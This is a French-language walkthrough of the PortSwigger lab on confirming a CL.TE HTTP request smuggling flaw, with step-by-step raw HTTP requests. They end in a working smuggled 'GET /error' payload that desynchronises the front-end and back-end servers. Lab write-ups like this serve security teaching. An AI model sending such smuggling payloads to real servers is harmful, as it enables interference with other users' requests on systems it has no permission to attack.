---
icon: right-left
---

# Confirmation d’une vulnérabilité CL.TE par réponses différentielles

### HTTP request smuggling, confirming a CL.TE vulnerability via differential responses

{% embed url="https://portswigger.net/web-security/request-smuggling/finding/lab-confirming-cl-te-via-differential-responses" %}

Ce laboratoire utilise un serveur frontal et un serveur interne. Le serveur frontal **ne gère pas l’encodage chunked**.\
L’objectif est de **smuggler une requête vers le back-end** afin que la requête suivante vers **/** déclenche une réponse **404 Not Found**.

> **Note :** Même si le labo accepte HTTP/2, la méthode requise n’est exploitable qu’en HTTP/1.\
> **Astuce :** Le plugin _HTTP Request Smuggler_ de Burp aide à recalculer automatiquement les longueurs.

#### Observation initiale

Le front-end interprète **Content-Length**, tandis que le back-end se base sur **Transfer-Encoding**.\
En envoyant une requête minimale :

```http
POST / HTTP/1.1
Host: 0a34007903bfec2580c6353400dd0061.web-security-academy.net
Content-Length: 0
```

Puis en ajoutant un paramètre, la longueur passe logiquement à 9 :

```http
POST / HTTP/1.1
Host: 0a34007903bfec2580c6353400dd0061.web-security-academy.net
Content-Length: 9

test=test
```

<figure><img src="../../.gitbook/assets/{751773DB-6956-43BE-97C5-9CCFB6D2E522}.png" alt=""><figcaption></figcaption></figure>

Pour éviter que la longueur soit recalculée automatiquement, on introduit un nouvel en-tête.

<figure><img src="../../.gitbook/assets/{7206813E-CDA2-44EC-9369-E94423B8F8AA}.png" alt="" width="392"><figcaption></figcaption></figure>

#### Ajout de _Transfer-Encoding_

Si l’on ajoute :

```http
Transfer-Encoding: chunked
```

le serveur retourne une erreur de désynchronisation :

HTTP/1.1 500 Internal Server Error

<figure><img src="../../.gitbook/assets/{C171A1B3-15D7-4078-B870-5D1DDA3CACD0}.png" alt=""><figcaption></figcaption></figure>

En revanche, en envoyant une charge chunked valide :

```http
Content-Length: 13
Transfer-Encoding: chunked

3
abc
0
```

<figure><img src="../../.gitbook/assets/{ACA848F4-07C4-4180-9BC4-B99072B5697D}.png" alt=""><figcaption></figcaption></figure>

la réponse revient en **200 OK**.

<figure><img src="../../.gitbook/assets/{A8E53A08-B664-4A50-B9BB-2F01E0632796}.png" alt=""><figcaption></figcaption></figure>

On peut également tester :

```http
Content-Length: 5
Transfer-Encoding: chunked

0

```

#### Injection d’une requête vers le back-end

Pour obtenir un **404**, il faut forcer le back-end à traiter une requête additionnelle.\
Si l’on ajoute :

```http
GET /error HTTP/1.1
Test: A
```

et que le back-end interprète correctement la requête smuggled, il exécute bien le `GET /error`.

Exemple complet :

```http
POST / HTTP/1.1
Host: 0a34007903bfec2580c6353400dd0061.web-security-academy.net
Content-Length: 41
Transfer-Encoding: chunked

3
abc
0

GET /error HTTP/1.1
Test: A
```

La première réponse revient en **200**, mais la requête suivante envoyée par le navigateur déclenche alors un **404**, preuve de la désynchronisation.

<figure><img src="../../.gitbook/assets/{358FEBF5-1195-45B1-93C9-52F847AC52E0}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{11E01436-C59A-42F7-B100-5D6F83A83BB9}.png" alt=""><figcaption></figcaption></figure>

#### Variation : exécuter une autre page

Si l’on veut que le back-end exécute une autre ressource, par exemple :

```http
GET /post?postId=4 HTTP/1.1
Test: A
```

alors la page principale affichera le contenu correspondant au post 4, confirmant que la requête smuggled a été traitée par le back-end.

<figure><img src="../../.gitbook/assets/{6279EA55-8624-4BD1-9142-57FC93502AB2}.png" alt=""><figcaption></figcaption></figure>
